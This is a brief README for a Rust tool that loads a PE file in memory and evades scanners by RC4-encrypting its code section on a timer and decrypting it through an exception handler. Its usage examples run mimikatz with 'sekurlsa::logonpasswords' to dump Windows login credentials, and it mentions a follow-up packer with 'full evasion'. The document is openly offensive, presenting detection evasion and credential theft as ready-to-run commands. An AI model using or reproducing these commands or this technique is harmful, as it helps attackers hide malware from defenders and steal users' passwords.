# PeFluctuation_Rust (Standalone)
 
**What:** Standalone PE loader with runtime memory encryption. Reads a PE from disk, injects locally, and runs PeFluctuation: timer encrypts .text with RC4 → marks PAGE_READONLY → VEH catches access violation → decrypts → marks PAGE_EXECUTE_READ → re-arms timer.
 
**Build:**
```
rustup default stable
cargo build --release
```
 
**Usage:**
```
PeFluctuation.exe -pe mimikatz.exe
PeFluctuation.exe -pe mimikatz.exe -parm privilege::debug sekurlsa::logonpasswords exit
PeFluctuation.exe -pe MyDll.dll -fptr ExportedFunc
```
 
**Notes:** Uses pure Rust RC4 and direct WinAPI calls (no indirect syscalls, no API hashing). This was the first project — PePacker builds on it with full evasion.
 
---
